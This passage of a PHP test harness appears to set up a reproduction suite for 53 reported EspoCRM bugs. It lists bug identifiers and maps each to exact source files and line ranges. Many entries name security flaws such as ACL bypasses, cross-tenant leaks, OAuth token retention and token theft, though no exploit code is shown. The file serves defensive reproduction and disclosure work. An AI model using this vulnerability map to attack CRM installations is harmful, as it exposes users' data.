<?php
/************************************************************************
 * This file is part of EspoCRM.
 *
 * EspoCRM – Open Source CRM application.
 * Copyright (C) 2014-2026 EspoCRM, Inc.
 * Website: https://www.espocrm.com
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
 * GNU Affero General Public License for more details.
 *
 * You should have received a copy of the GNU Affero General Public License
 * along with this program. If not, see <https://www.gnu.org/licenses/>.
 *
 * The interactive user interfaces in modified source and object code versions
 * of this program must display Appropriate Legal Notices, as required under
 * Section 5 of the GNU Affero General Public License version 3.
 *
 * In accordance with Section 7(b) of the GNU Affero General Public License version 3,
 * these Appropriate Legal Notices must retain the display of the "EspoCRM" word.
 ************************************************************************/

declare(strict_types=1);

use Espo\Classes\Jobs\AuthTokenControl;
use Espo\Classes\Jobs\SendEmailNotifications;
use Espo\Classes\Jobs\SendScheduledEmails;
use Espo\Classes\Select\Email\AdditionalAppliers\Main as EmailMainApplier;
use Espo\Controllers\DashboardTemplate as DashboardTemplateController;
use Espo\Controllers\ExternalAccount as ExternalAccountController;
use Espo\Controllers\Preferences as PreferencesController;
use Espo\Core\Acl;
use Espo\Core\Acl\Cache\Clearer as AclCacheClearer;
use Espo\Core\Acl\Permission;
use Espo\Core\Acl\Scope as AclScope;
use Espo\Core\Acl\Table;
use Espo\Core\AclManager;
use Espo\Core\Action\Actions\Merge\Merger;
use Espo\Core\Action\Params as ActionParams;
use Espo\Core\Action\Service as ActionService;
use Espo\Core\Api\AuthBuilderFactory;
use Espo\Core\Api\RequestWrapper;
use Espo\Core\Api\ResponseWrapper;
use Espo\Core\Application;
use Espo\Core\Application\ApplicationParams;
use Espo\Core\ApplicationState;
use Espo\Core\Authentication\Authentication;
use Espo\Core\Authentication\AuthenticationData;
use Espo\Core\Authentication\HeaderKey;
use Espo\Core\Authentication\TwoFactor\Email\EmailLogin;
use Espo\Core\Authentication\TwoFactor\Email\Util as TwoFactorEmailUtil;
use Espo\Core\Binding\Binder;
use Espo\Core\Binding\BindingContainerBuilder;
use Espo\Core\Binding\BindingProcessor;
use Espo\Core\Console\Command\Params as ConsoleCommandParams;
use Espo\Core\Console\Commands\AclCheck;
use Espo\Core\Console\IO as ConsoleIO;
use Espo\Core\Currency\Rates as CurrencyRates;
use Espo\Core\DataManager;
use Espo\Core\Exceptions\BadRequest;
use Espo\Core\Exceptions\Conflict;
use Espo\Core\Exceptions\Error as EspoError;
use Espo\Core\Exceptions\ErrorSilent as EspoErrorSilent;
use Espo\Core\Exceptions\Forbidden;
use Espo\Core\Exceptions\NotFound;
use Espo\Core\Field\Date;
use Espo\Core\Field\DateTime;
use Espo\Core\FileStorage\Manager as FileStorageManager;
use Espo\Core\FileStorage\Storages\EspoUploadDir;
use Espo\Core\HttpClient\Client as HttpClientInstance;
use Espo\Core\HttpClient\ClientFactory as HttpClientFactory;
use Espo\Core\HttpClient\Options as HttpClientOptions;
use Espo\Core\HttpClient\Protocol as HttpClientProtocol;
use Espo\Core\Job\Job as JobInterface;
use Espo\Core\Job\Job\Data as JobData;
use Espo\Core\Job\Job\Status as JobStatus;
use Espo\Core\Job\JobDataLess as JobDataLessInterface;
use Espo\Core\Job\JobFactory;
use Espo\Core\Job\JobRunner;
use Espo\Core\Job\JobSchedulerFactory;
use Espo\Core\Job\QueueName;
use Espo\Core\Job\QueueUtil;
use Espo\Core\Mail\Exceptions\NoSmtp;
use Espo\Core\Mail\Sender\TransportPreparator;
use Espo\Core\Mail\Sender\TransportPreparatorFactory;
use Espo\Core\Mail\SmtpParams;
use Espo\Core\MassAction\Actions\MassConvertCurrency;
use Espo\Core\MassAction\Data as MassActionData;
use Espo\Core\MassAction\Jobs\Process as MassActionProcessJob;
use Espo\Core\MassAction\MassAction as MassActionInterface;
use Espo\Core\MassAction\MassActionFactory;
use Espo\Core\MassAction\Params as MassActionParams;
use Espo\Core\MassAction\Result as MassActionResult;
use Espo\Core\MassAction\Service as MassActionService;
use Espo\Core\MassAction\ServiceParams as MassActionServiceParams;
use Espo\Core\ORM\ConfigDataProvider as OrmConfigDataProvider;
use Espo\Core\ORM\EntityManager;
use Espo\Core\ORM\Repository\Option\SaveOption;
use Espo\Core\Portal\Acl\Table as PortalTable;
use Espo\Core\Portal\Application as PortalApplication;
use Espo\Core\Record\CreateParams;
use Espo\Core\Record\DeleteParams;
use Espo\Core\Record\ReadParams;
use Espo\Core\Record\ServiceContainer;
use Espo\Core\Record\UpdateParams;
use Espo\Core\Select\SearchParams;
use Espo\Core\Select\SelectBuilderFactory;
use Espo\Core\Select\Where\Item as WhereItem;
use Espo\Core\Select\Where\Item\Data\Date as WhereDateData;
use Espo\Core\Select\Where\Item\Type as WhereItemType;
use Espo\Core\Select\Where\ItemBuilder;
use Espo\Core\Session\Session;
use Espo\Core\Utils\Acl\UserAclManagerProvider;
use Espo\Core\Utils\Config;
use Espo\Core\Utils\Config\ConfigWriter;
use Espo\Core\Utils\Event\EventDispatcher;
use Espo\Core\Utils\Log;
use Espo\Core\Utils\Metadata;
use Espo\Core\Utils\PasswordHash;
use Espo\Core\Utils\Security\HostCheck;
use Espo\Core\Utils\Security\UrlCheck;
use Espo\Core\Webhook\Queue as WebhookQueue;
use Espo\Core\Webhook\Sender as WebhookSender;
use Espo\Core\WebSocket\Sender as WebSocketSender;
use Espo\Core\WebSocket\Submission as WebSocketSubmission;
use Espo\Entities\ActionHistoryRecord;
use Espo\Entities\Attachment;
use Espo\Entities\AuthLogRecord;
use Espo\Entities\AuthToken;
use Espo\Entities\Autofollow;
use Espo\Entities\CurrencyRecord;
use Espo\Entities\CurrencyRecordRate;
use Espo\Entities\DashboardTemplate;
use Espo\Entities\Email;
use Espo\Entities\EmailAccount;
use Espo\Entities\EmailAddress;
use Espo\Entities\EmailTemplate;
use Espo\Entities\Export as ExportEntity;
use Espo\Entities\ExternalAccount;
use Espo\Entities\GroupEmailFolder;
use Espo\Entities\Import as ImportEntity;
use Espo\Entities\ImportError;
use Espo\Entities\InboundEmail;
use Espo\Entities\Integration;
use Espo\Entities\Job as JobEntity;
use Espo\Entities\MassAction as MassActionEntity;
use Espo\Entities\Note;
use Espo\Entities\Notification;
use Espo\Entities\PasswordChangeRequest;
use Espo\Entities\PhoneNumber;
use Espo\Entities\Pipeline;
use Espo\Entities\PipelineStage;
use Espo\Entities\Portal;
use Espo\Entities\PortalRole;
use Espo\Entities\Preferences;
use Espo\Entities\Role;
use Espo\Entities\ScheduledJob;
use Espo\Entities\Team;
use Espo\Entities\Template;
use Espo\Entities\TwoFactorCode;
use Espo\Entities\User;
use Espo\Entities\UserData;
use Espo\Entities\Webhook;
use Espo\Entities\WebhookEventQueueItem;
use Espo\Entities\WebhookQueueItem;
use Espo\Entities\WorkingTimeCalendar;
use Espo\Entities\WorkingTimeRange;
use Espo\EntryPoints\Avatar;
use Espo\EntryPoints\Download;
use Espo\Modules\Crm\Entities\Account;
use Espo\Modules\Crm\Entities\Call;
use Espo\Modules\Crm\Entities\Campaign;
use Espo\Modules\Crm\Entities\CampaignLogRecord;
use Espo\Modules\Crm\Entities\CaseObj;
use Espo\Modules\Crm\Entities\Contact;
use Espo\Modules\Crm\Entities\Document;
use Espo\Modules\Crm\Entities\Lead;
use Espo\Modules\Crm\Entities\MassEmail;
use Espo\Modules\Crm\Entities\Meeting;
use Espo\Modules\Crm\Entities\Opportunity;
use Espo\Modules\Crm\Entities\Reminder;
use Espo\Modules\Crm\Entities\TargetList;
use Espo\Modules\Crm\Entities\Task;
use Espo\Modules\Crm\Jobs\ProcessMassEmail;
use Espo\Modules\Crm\Jobs\SendEmailReminders;
use Espo\Modules\Crm\Jobs\SubmitPopupReminders;
use Espo\Modules\Crm\Tools\Activities\PopupNotificationsProvider;
use Espo\Modules\Crm\Tools\Activities\Upcoming\Params as UpcomingParams;
use Espo\Modules\Crm\Tools\Activities\UpcomingService;
use Espo\Modules\Crm\Tools\Calendar\Api\GetBusyRanges;
use Espo\Modules\Crm\Tools\Calendar\Service as CalendarService;
use Espo\Modules\Crm\Tools\Lead\Convert\Params as LeadConvertParams;
use Espo\Modules\Crm\Tools\Lead\Convert\Values as LeadConvertValues;
use Espo\Modules\Crm\Tools\Lead\ConvertService as LeadConvertService;
use Espo\Modules\Crm\Tools\MassEmail\QueueCreator as MassEmailQueueCreator;
use Espo\Modules\Crm\Tools\Meeting\Service as MeetingService;
use Espo\Modules\Crm\Tools\TargetList\OptOutService;
use Espo\ORM\Collection as OrmCollection;
use Espo\ORM\Entity;
use Espo\ORM\Query\Part\Condition;
use Espo\ORM\Query\Part\Expression;
use Espo\ORM\Query\Part\Where\AndGroup;
use Espo\Repositories\UserData as UserDataRepository;
use Espo\Services\Integration as IntegrationService;
use Espo\Services\User as UserService;
use Espo\Tools\Attachment\FieldData as AttachmentFieldData;
use Espo\Tools\Attachment\Service as AttachmentToolService;
use Espo\Tools\Attachment\UploadService as AttachmentUploadService;
use Espo\Tools\Attachment\UploadUrlService;
use Espo\Tools\Currency\Conversion\EntityConverter;
use Espo\Tools\Currency\Conversion\EntityConverterFactory;
use Espo\Tools\Currency\Events\CurrencyRateUpdate;
use Espo\Tools\Dashboard\Service as DashboardService;
use Espo\Tools\DataPrivacy\Erasor as DataPrivacyErasor;
use Espo\Tools\Email\Api\PostImportEml;
use Espo\Tools\Email\Api\PostSendTest;
use Espo\Tools\Email\Folder;
use Espo\Tools\Email\SendService as EmailSendService;
use Espo\Tools\EmailNotification\Jobs\NotifyAboutAssignment;
use Espo\Tools\EmailTemplate\Data as EmailTemplateData;
use Espo\Tools\EmailTemplate\Params as EmailTemplateParams;
use Espo\Tools\EmailTemplate\Processor as EmailTemplateProcessor;
use Espo\Tools\Export\Export as ExportTool;
use Espo\Tools\Export\Factory as ExportFactory;
use Espo\Tools\Export\Jobs\Process as ExportProcessJob;
use Espo\Tools\Export\Params as ExportParams;
use Espo\Tools\Export\Result as ExportResult;
use Espo\Tools\Export\Service as ExportService;
use Espo\Tools\Export\ServiceParams as ExportServiceParams;
use Espo\Tools\GlobalSearch\Service as GlobalSearchService;
use Espo\Tools\Import\Import as ImportTool;
use Espo\Tools\Import\Jobs\RunIdle as ImportRunIdleJob;
use Espo\Tools\Import\Params as ImportParams;
use Espo\Tools\Import\Result as ImportResult;
use Espo\Tools\Import\Service as ImportService;
use Espo\Tools\Notification\GroupAllService as NotificationGroupAllService;
use Espo\Tools\Notification\RecordService as NotificationRecordService;
use Espo\Tools\OAuthServer\ClientType as OAuthClientType;
use Espo\Tools\OAuthServer\Entities\AccessToken as OAuthAccessToken;
use Espo\Tools\OAuthServer\Entities\AuthorizationCode as OAuthAuthorizationCode;
use Espo\Tools\OAuthServer\Entities\Client as OAuthClient;
use Espo\Tools\OAuthServer\Entities\ClientSecret as OAuthClientSecret;
use Espo\Tools\OAuthServer\Entities\RefreshToken as OAuthRefreshToken;
use Espo\Tools\OAuthServer\EntryPoints\Authorize as OAuthAuthorizeEntryPoint;
use Espo\Tools\OAuthServer\EntryPoints\AuthorizeComplete as OAuthAuthorizeCompleteEntryPoint;
use Espo\Tools\OAuthServer\EntryPoints\Token as OAuthTokenEntryPoint;
use Espo\Tools\Pdf\Dompdf\ImageSourceProvider as DompdfImageSourceProvider;
use Espo\Tools\Pipeline\PipelineDataProvider;
use Espo\Tools\Stream\GlobalRecordService as GlobalStreamRecordService;
use Espo\Tools\Stream\Jobs\ControlFollowers;
use Espo\Tools\Stream\RecordService as StreamRecordService;
use Espo\Tools\Stream\Service as StreamService;
use Espo\Tools\Stream\UserRecordService as UserStreamRecordService;
use Espo\Tools\UserSecurity\Password\Jobs\SendAccessInfo;
use Espo\Tools\UserSecurity\Password\RecoveryService as PasswordRecoveryService;
use Espo\Tools\UserSecurity\Password\Service as PasswordService;
use Espo\Tools\UserSecurity\Service as UserSecurityService;
use Espo\Tools\WorkingTime\Calendar;
use Espo\Tools\WorkingTime\Calendar\WorkingDate;
use Espo\Tools\WorkingTime\Calendar\WorkingWeekday;
use Espo\Tools\WorkingTime\CalendarFactory;
use Espo\Tools\WorkingTime\Extractor;
use Espo\Tools\WorkingTime\Util\CalendarUtil;
use GuzzleHttp\Psr7\Response as GuzzlePsr7Response;
use Monolog\Handler\AbstractProcessingHandler;
use Monolog\Level;
use Monolog\LogRecord;
use Psr\Http\Message\RequestInterface;
use Psr\Http\Message\ResponseInterface;
use Slim\Psr7\Factory\ServerRequestFactory;
use Slim\Psr7\Response;
use Symfony\Component\Mailer\Envelope;
use Symfony\Component\Mailer\SentMessage;
use Symfony\Component\Mailer\Transport\TransportInterface;
use Symfony\Component\Mime\Address;
use Symfony\Component\Mime\Email as SymfonyMimeEmail;
use Symfony\Component\Mime\RawMessage;

/**
 * Self-contained real-MariaDB reproduction suite for the 53 confirmed live HEAD bugs.
 *
 * Boots an isolated installed EspoCRM copy via the real Installer lifecycle against
 * a fresh MariaDB schema, creates real database entities, invokes real EspoCRM
 * services/queries (zero DB/EntityManager mocking), and reports REPRODUCED | FIXED | ERROR
 * with concrete evidence for each bug.
 *
 * Exit codes:
 *   0 - All selected bugs executed cleanly with valid REPRODUCED/FIXED verdicts (0 errors).
 *   1 - Script/environment error or at least one bug produced status = ERROR.
 */

const BUG_01_ID = 'BUG-01-timezone-allday-date-filter';
const BUG_02_ID = 'BUG-02-workingtime-coupled-double-bug';
const BUG_03_ID = 'BUG-03-email-2fa-final-attempt-off-by-one';
const BUG_04_ID = 'BUG-04-email-sent-folder-group-trash-column';
const BUG_05_ID = 'BUG-05-targetlist-cancel-optout-wrong-hook-name';
const BUG_06_ID = 'BUG-06-import-acl-bypass';
const BUG_07_ID = 'BUG-07-import-service-revert-delete-acl';
const BUG_08_ID = 'BUG-08-export-job-deactivated-user-acl';
const BUG_09_ID = 'BUG-09-account-delete-contact-dangling-fk';
const BUG_10_ID = 'BUG-10-authtoken-control-and-vs-or';
const BUG_11_ID = 'BUG-11-queue-dedup-wipes-all-pending';
const BUG_12_ID = 'BUG-12-massaction-idle-bypass-and-inactive-user';
const BUG_13_ID = 'BUG-13-team-delete-restore-stale-acl-cache';
const BUG_14_ID = 'BUG-14-user-delete-restore-2fa-wiped';
const BUG_15_ID = 'BUG-15-webhook-deactivated-api-user-exfil';
const BUG_16_ID = 'BUG-16-reminders-deactivated-and-revoked-acl-leak';
const BUG_17_ID = 'BUG-17-email-phone-scalar-wipe-and-acl-bypass';
const BUG_18_ID = 'BUG-18-linkcheck-parenttype-change-bypass';
const BUG_19_ID = 'BUG-19-pipeline-cascade-restore-order-and-cache';
const BUG_20_ID = 'BUG-20-import-runidle-created-by-system';
const BUG_21_ID = 'BUG-21-scheduled-emails-deactivated-and-system-modifier';
const BUG_22_ID = 'BUG-22-email-notifications-deactivated-and-revoked-acl-leak';
const BUG_23_ID = 'BUG-23-assignment-notification-deactivated-and-field-acl-leak';
const BUG_24_ID = 'BUG-24-mass-email-acl-bypass-and-forbidden-field-exfil';
const BUG_25_ID = 'BUG-25-control-followers-portal-skip-cross-tenant-leak';
const BUG_26_ID = 'BUG-26-send-access-info-overwrites-inactive-or-api-password';
const BUG_27_ID = 'BUG-27-password-change-leaves-oauth-tokens-active';
const BUG_28_ID = 'BUG-28-oauth-refresh-and-deactivation-token-retention';
const BUG_29_ID = 'BUG-29-password-recovery-accepts-deactivated-disabled-expired';
const BUG_30_ID = 'BUG-30-user-security-skips-admin-password-and-superadmin-2fa';
const BUG_31_ID = 'BUG-31-activities-upcoming-cross-user-acl-bypass';
const BUG_32_ID = 'BUG-32-merge-links-bypass-acl-and-portal-cross-tenant';
const BUG_33_ID = 'BUG-33-meeting-call-get-attendees-swapped-acl-args';
const BUG_34_ID = 'BUG-34-fulltext-and-globalsearch-bypass-field-read-acl';
const BUG_35_ID = 'BUG-35-user-stream-cross-user-and-own-acl-bypass';
const BUG_36_ID = 'BUG-36-global-stream-leaks-read-no-related-and-emails';
const BUG_37_ID = 'BUG-37-portal-note-create-stream-no-bypass';
const BUG_38_ID = 'BUG-38-lead-convert-hijacks-unrelated-activities-and-edit-no-acl';
const BUG_39_ID = 'BUG-39-linkcheck-columns-bypass-and-readonly-columns';
const BUG_40_ID = 'BUG-40-batch-spa-portal-acl-avatar-busyranges-ws-sendtest';
const BUG_41_ID = 'BUG-41-portal-notification-live-note-and-attachment-acl-bypass';
const BUG_42_ID = 'BUG-42-scheduled-email-impersonation-bypass';
const BUG_43_ID = 'BUG-43-currency-convert-scientific-negative-and-mass-continue';
const BUG_44_ID = 'BUG-44-preferences-body-id-cross-user-overwrite';
const BUG_45_ID = 'BUG-45-where-dotted-relation-acl-and-field-bypass';
const BUG_46_ID = 'BUG-46-import-eml-secret-parent-and-acl-bypass';
const BUG_47_ID = 'BUG-47-note-export-list-and-portal-acl-bypass';
const BUG_48_ID = 'BUG-48-email-attachment-mutation-and-link-acl-bypass';
const BUG_49_ID = 'BUG-49-external-account-integration-acl-and-token-theft';
const BUG_50_ID = 'BUG-50-dashboard-template-scoped-admin-acl-bypass';
const BUG_51_ID = 'BUG-51-upload-url-raw-filename-copy-dompdf-and-varchar-overflow';
const BUG_52_ID = 'BUG-52-dataprivacy-erasor-composite-field-edit-acl-bypass';
const BUG_53_ID = 'BUG-53-duplicate-check-acl-bypass-and-read-no-exfil';

const ALL_BUG_IDS = [
    BUG_01_ID,
    BUG_02_ID,
    BUG_03_ID,
    BUG_04_ID,
    BUG_05_ID,
    BUG_06_ID,
    BUG_07_ID,
    BUG_08_ID,
    BUG_09_ID,
    BUG_10_ID,
    BUG_11_ID,
    BUG_12_ID,
    BUG_13_ID,
    BUG_14_ID,
    BUG_15_ID,
    BUG_16_ID,
    BUG_17_ID,
    BUG_18_ID,
    BUG_19_ID,
    BUG_20_ID,
    BUG_21_ID,
    BUG_22_ID,
    BUG_23_ID,
    BUG_24_ID,
    BUG_25_ID,
    BUG_26_ID,
    BUG_27_ID,
    BUG_28_ID,
    BUG_29_ID,
    BUG_30_ID,
    BUG_31_ID,
    BUG_32_ID,
    BUG_33_ID,
    BUG_34_ID,
    BUG_35_ID,
    BUG_36_ID,
    BUG_37_ID,
    BUG_38_ID,
    BUG_39_ID,
    BUG_40_ID,
    BUG_41_ID,
    BUG_42_ID,
    BUG_43_ID,
    BUG_44_ID,
    BUG_45_ID,
    BUG_46_ID,
    BUG_47_ID,
    BUG_48_ID,
    BUG_49_ID,
    BUG_50_ID,
    BUG_51_ID,
    BUG_52_ID,
    BUG_53_ID,
];

const BUG_SOURCE_FILES = [
    BUG_01_ID => 'application/Espo/Modules/Crm/Classes/Select/Meeting/Where/DateTimeItemTransformer.php:80-90; '
        . 'application/Espo/Core/Select/Where/Item.php:163-173',
    BUG_02_ID => 'application/Espo/Tools/WorkingTime/UserCalendar.php:270-279,311-320; '
        . 'application/Espo/Tools/WorkingTime/TeamCalendar.php:225-234; '
        . 'application/Espo/Tools/WorkingTime/SpecificCalendar.php:177-186; '
        . 'application/Espo/Tools/WorkingTime/Extractor.php:51,155',
    BUG_03_ID => 'application/Espo/Core/Authentication/TwoFactor/Email/Util.php:115-126',
    BUG_04_ID => 'application/Espo/Classes/Select/Email/Where/ItemConverters/InFolder.php:130',
    BUG_05_ID => 'application/Espo/Modules/Crm/Tools/TargetList/OptOutService.php:121',
    BUG_06_ID => 'application/Espo/Tools/Import/Import.php:486-700,1511-1562',
    BUG_07_ID => 'application/Espo/Tools/Import/Service.php:205-295,356-416',
    BUG_08_ID => 'application/Espo/Tools/Export/Jobs/Process.php:55-92,137-152',
    BUG_09_ID => 'application/Espo/Modules/Crm/Hooks/Contact/Accounts.php:120; '
        . 'application/Espo/Modules/Crm/Resources/metadata/entityDefs/Contact.json:582-586',
    BUG_10_ID => 'application/Espo/Classes/Jobs/AuthTokenControl.php:107-126',
    BUG_11_ID => 'application/Espo/Core/Job/QueueUtil.php:427-457',
    BUG_12_ID => 'application/Espo/Core/MassAction/MassActionFactory.php:69-83; '
        . 'application/Espo/Core/MassAction/Jobs/Process.php:134-149',
    BUG_13_ID => 'application/Espo/Resources/metadata/recordDefs/Team.json:8-20; '
        . 'application/Espo/Core/Acl/Table/DefaultTable.php:123-138',
    BUG_14_ID => 'application/Espo/Classes/Record/User/DeletedRestorer.php:42-69; '
        . 'application/Espo/Repositories/User.php:108-117',
    BUG_15_ID => 'application/Espo/Core/Webhook/Queue.php:186-199',
    BUG_16_ID => 'application/Espo/Modules/Crm/Jobs/SubmitPopupReminders.php:89-165; '
        . 'application/Espo/Modules/Crm/Tools/Activities/PopupNotificationsProvider.php:67-149; '
        . 'application/Espo/Modules/Crm/Jobs/SendEmailReminders.php:55-94; '
        . 'application/Espo/Modules/Crm/Tools/Reminder/Sender/EmailReminder.php:71-103',
    BUG_17_ID => 'application/Espo/Core/FieldProcessing/EmailAddress/Saver.php:426-569; '
        . 'application/Espo/Core/FieldProcessing/PhoneNumber/Saver.php:471-580',
    BUG_18_ID => 'application/Espo/Core/Record/Access/LinkCheck.php:594-613',
    BUG_19_ID => 'application/Espo/Core/Record/Deleted/DefaultRestorer.php:76-157; '
        . 'application/Espo/Hooks/PipelineStage/Order.php:97-100',
    BUG_20_ID => 'application/Espo/Tools/Import/Import.php:575-580; '
        . 'application/Espo/Tools/Import/Jobs/RunIdle.php:51-101',
    BUG_21_ID => 'application/Espo/Classes/Jobs/SendScheduledEmails.php:107-114,143-164; '
        . 'application/Espo/Tools/Email/SendService.php:264',
    BUG_22_ID => 'application/Espo/Classes/Jobs/SendEmailNotifications.php:45-48; '
        . 'application/Espo/Tools/EmailNotification/Processor.php:261-377,379-572,618-862',
    BUG_23_ID => 'application/Espo/Tools/EmailNotification/Jobs/NotifyAboutAssignment.php:43-52; '
        . 'application/Espo/Tools/EmailNotification/AssignmentProcessor.php:67-197',
    BUG_24_ID => 'application/Espo/Modules/Crm/Jobs/ProcessMassEmail.php:53-100; '
        . 'application/Espo/Modules/Crm/Tools/MassEmail/QueueCreator.php:83-254; '
        . 'application/Espo/Modules/Crm/Tools/MassEmail/SendingProcessor.php:93-192,242-339',
    BUG_25_ID => 'application/Espo/Tools/Stream/Jobs/ControlFollowers.php:78-103; '
        . 'application/Espo/Tools/Stream/HookProcessor.php:515-543',
    BUG_26_ID => 'application/Espo/Tools/UserSecurity/Password/Jobs/SendAccessInfo.php:55-71; '
        . 'application/Espo/Tools/UserSecurity/Password/Service.php:233-252',
    BUG_27_ID => 'application/Espo/Tools/UserSecurity/Password/Service.php:135-142,161-225,261-309; '
        . 'application/Espo/Services/User.php:131-164; '
        . 'application/Espo/Hooks/User/IncrementPasswordVersion.php:43-58; '
        . 'application/Espo/Tools/OAuthServer/Login/OAuthLogin.php:56-115',
    BUG_28_ID => 'application/Espo/Tools/OAuthServer/League/Repositories/RefreshTokenRepository.php:111-121; '
        . 'application/Espo/Tools/OAuthServer/League/Repositories/AuthCodeRepository.php:108-118; '
        . 'application/Espo/Tools/OAuthServer/Scope/UserAvailableScopesFilter.php:48-67; '
        . 'application/Espo/Classes/RecordHooks/User/AfterUpdate.php:50-69; '
        . 'application/Espo/Repositories/User.php:95-117',
    BUG_29_ID => 'application/Espo/Tools/UserSecurity/Password/RecoveryService.php:92-108; '
        . 'application/Espo/Tools/UserSecurity/Password/Service.php:116-126,161-225; '
        . 'application/Espo/Resources/metadata/entityDefs/PasswordChangeRequest.json:2-20',
    BUG_30_ID => 'application/Espo/Tools/UserSecurity/Service.php:77-84,115-125,191-215,300-309; '
        . 'application/Espo/Core/Authentication/TwoFactor/Totp/TotpUserSetup.php:55-69,96-107',
    BUG_31_ID => 'application/Espo/Modules/Crm/Tools/Activities/UpcomingService.php:90-251',
    BUG_32_ID => 'application/Espo/Core/Action/Actions/Merge/Merger.php:101-170,243-267,269-340,453-462',
    BUG_33_ID => 'application/Espo/Modules/Crm/Tools/Meeting/Service.php:210-255',
    BUG_34_ID => 'application/Espo/Core/Select/Text/Applier.php:71-103,173-188; '
        . 'application/Espo/Core/Select/Text/FullTextSearch/DefaultDataComposer.php:52-119; '
        . 'application/Espo/Tools/GlobalSearch/Service.php:178-246',
    BUG_35_ID => 'application/Espo/Tools/Stream/UserRecordService.php:79-116,126-153,437-478; '
        . 'application/Espo/Tools/Stream/RecordService/QueryHelper.php:123-244; '
        . 'application/Espo/Tools/Stream/NoteAccessControl.php:44-98',
    BUG_36_ID => 'application/Espo/Tools/Stream/GlobalRecordService.php:70-146,212-237,378-405; '
        . 'application/Espo/Tools/Stream/RecordService/QueryHelper.php:255-284',
    BUG_37_ID => 'application/Espo/Classes/AclPortal/Note/AccessChecker.php:67-83; '
        . 'application/Espo/Classes/RecordHooks/Note/BeforeCreate.php:138-155',
    BUG_38_ID => 'application/Espo/Modules/Crm/Tools/Lead/ConvertService.php:85-121,419-520,546-565',
    BUG_39_ID => 'application/Espo/Core/Record/Access/LinkCheck.php:107-169; '
        . 'application/Espo/Core/Utils/FieldUtil.php:117-146; '
        . 'application/Espo/Modules/Crm/Resources/metadata/entityDefs/Email.json:11-22',
    BUG_40_ID => 'application/Espo/Core/Portal/AclManager.php:239-247; '
        . 'application/Espo/EntryPoints/Avatar.php:127-165; '
        . 'application/Espo/Modules/Crm/Tools/Calendar/Api/GetBusyRanges.php:50-77; '
        . 'application/Espo/Modules/Crm/Tools/Calendar/Service.php:996-1086; '
        . 'application/Espo/Core/Console/Commands/AclCheck.php:80-97,134-172; '
        . 'application/Espo/Hooks/Note/WebSocketSubmit.php:49-76; '
        . 'application/Espo/Tools/Email/Api/PostSendTest.php:68-128; '
        . 'application/Espo/Tools/Email/SendService.php:398-477',
    BUG_41_ID => 'application/Espo/Tools/Notification/RecordService.php:100-185,228-276,540-620; '
        . 'application/Espo/Tools/Notification/GroupAllService.php:105-155,415-434; '
        . 'application/Espo/Classes/AclPortal/Attachment/AccessChecker.php:60-171',
    BUG_42_ID => 'application/Espo/Classes/Jobs/SendScheduledEmails.php:107-164; '
        . 'application/Espo/Classes/RecordHooks/Email/CheckFromAddress.php:54-99; '
        . 'application/Espo/Tools/Email/SendService.php:185-270',
    BUG_43_ID => 'application/Espo/Core/Currency/Converter.php:107-113; '
        . 'application/Espo/Core/Action/Actions/ConvertCurrency.php:110-122; '
        . 'application/Espo/Core/MassAction/Actions/MassConvertCurrency.php:126-139',
    BUG_44_ID => 'application/Espo/Controllers/Preferences.php:91-104; '
        . 'application/Espo/Tools/App/PreferencesService.php:120-165; '
        . 'application/Espo/Repositories/Preferences.php:213-287',
    BUG_45_ID => 'application/Espo/Core/Select/Where/Applier.php:40-74; '
        . 'application/Espo/Core/Select/Where/Checker.php:155-340; '
        . 'application/Espo/Core/Select/Where/Converter.php:40-120; '
        . 'application/Espo/Core/Select/Where/ItemGeneralConverter.php:50-150; '
        . 'application/Espo/Core/Select/Where/Scanner.php:185-225',
    BUG_46_ID => 'application/Espo/Tools/Email/Api/PostImportEml.php:40-100; '
        . 'application/Espo/Tools/Email/ImportEmlService.php:45-100; '
        . 'application/Espo/Core/Mail/Importer/DefaultImporter.php:150-260; '
        . 'application/Espo/Core/Mail/Importer/DefaultParentFinder.php:64-250; '
        . 'application/Espo/Classes/Acl/ImportEml/AccessChecker.php:35-47',
    BUG_47_ID => 'application/Espo/Controllers/Note.php:30-37; '
        . 'application/Espo/Classes/Acl/Note/AccessChecker.php:40-150; '
        . 'application/Espo/Classes/AclPortal/Note/AccessChecker.php:40-150; '
        . 'application/Espo/Tools/Stream/RecordService.php:50-160; '
        . 'application/Espo/Tools/Stream/NoteAccessControl.php:40-90; '
        . 'application/Espo/Tools/Export/Service.php:50-140; '
        . 'application/Espo/Tools/Export/Export.php:70-180; '
        . 'application/Espo/Core/Select/AccessControl/Filters/OnlyOwn.php:40-75',
    BUG_48_ID => 'application/Espo/Resources/metadata/recordDefs/Attachment.json:1-19; '
        . 'application/Espo/Resources/metadata/recordDefs/Email.json:50-63; '
        . 'application/Espo/Classes/Record/Attachment/UpdateInputFilter.php:38-49; '
        . 'application/Espo/Tools/Attachment/UploadService.php:86-160; '
        . 'application/Espo/Core/Record/Access/LinkCheck.php:771-802; '
        . 'application/Espo/Tools/Email/SendService.php:119-246; '
        . 'application/Espo/Classes/RecordHooks/Email/AfterUpdate.php:58-63; '
        . 'application/Espo/Services/Email.php:71-80',
    BUG_49_ID => 'application/Espo/Controllers/ExternalAccount.php:44-107; '
        . 'application/Espo/Services/ExternalAccount.php:71-95; '
        . 'application/Espo/Tools/ExternalAccount/Service.php:99-164; '
        . 'application/Espo/Controllers/Integration.php:40-84; '
        . 'application/Espo/Services/Integration.php:59-135; '
        . 'application/Espo/Entities/Integration.php:153-180; '
        . 'application/Espo/Core/Htmlizer/Htmlizer.php:1087-1098; '
        . 'application/Espo/Tools/EmailTemplate/Processor.php:423-451; '
        . 'application/Espo/Tools/DataPrivacy/Erasor.php:78-103',
    BUG_50_ID => 'application/Espo/Controllers/DashboardTemplate.php:41-97; '
        . 'application/Espo/Tools/Dashboard/Service.php:42-128; '
        . 'application/Espo/Resources/metadata/scopes/DashboardTemplate.json:1-5; '
        . 'application/Espo/Core/Acl/Table/DefaultTable.php:222-230,291-317,701-742',
    BUG_51_ID => 'application/Espo/Tools/Attachment/UploadUrlService.php:70-165; '
        . 'application/Espo/Tools/Attachment/Checker.php:109-158; '
        . 'application/Espo/Tools/Pdf/Dompdf/ImageSourceProvider.php:59-88',
    BUG_52_ID => 'application/Espo/Tools/DataPrivacy/Erasor.php:78-115,177-186',
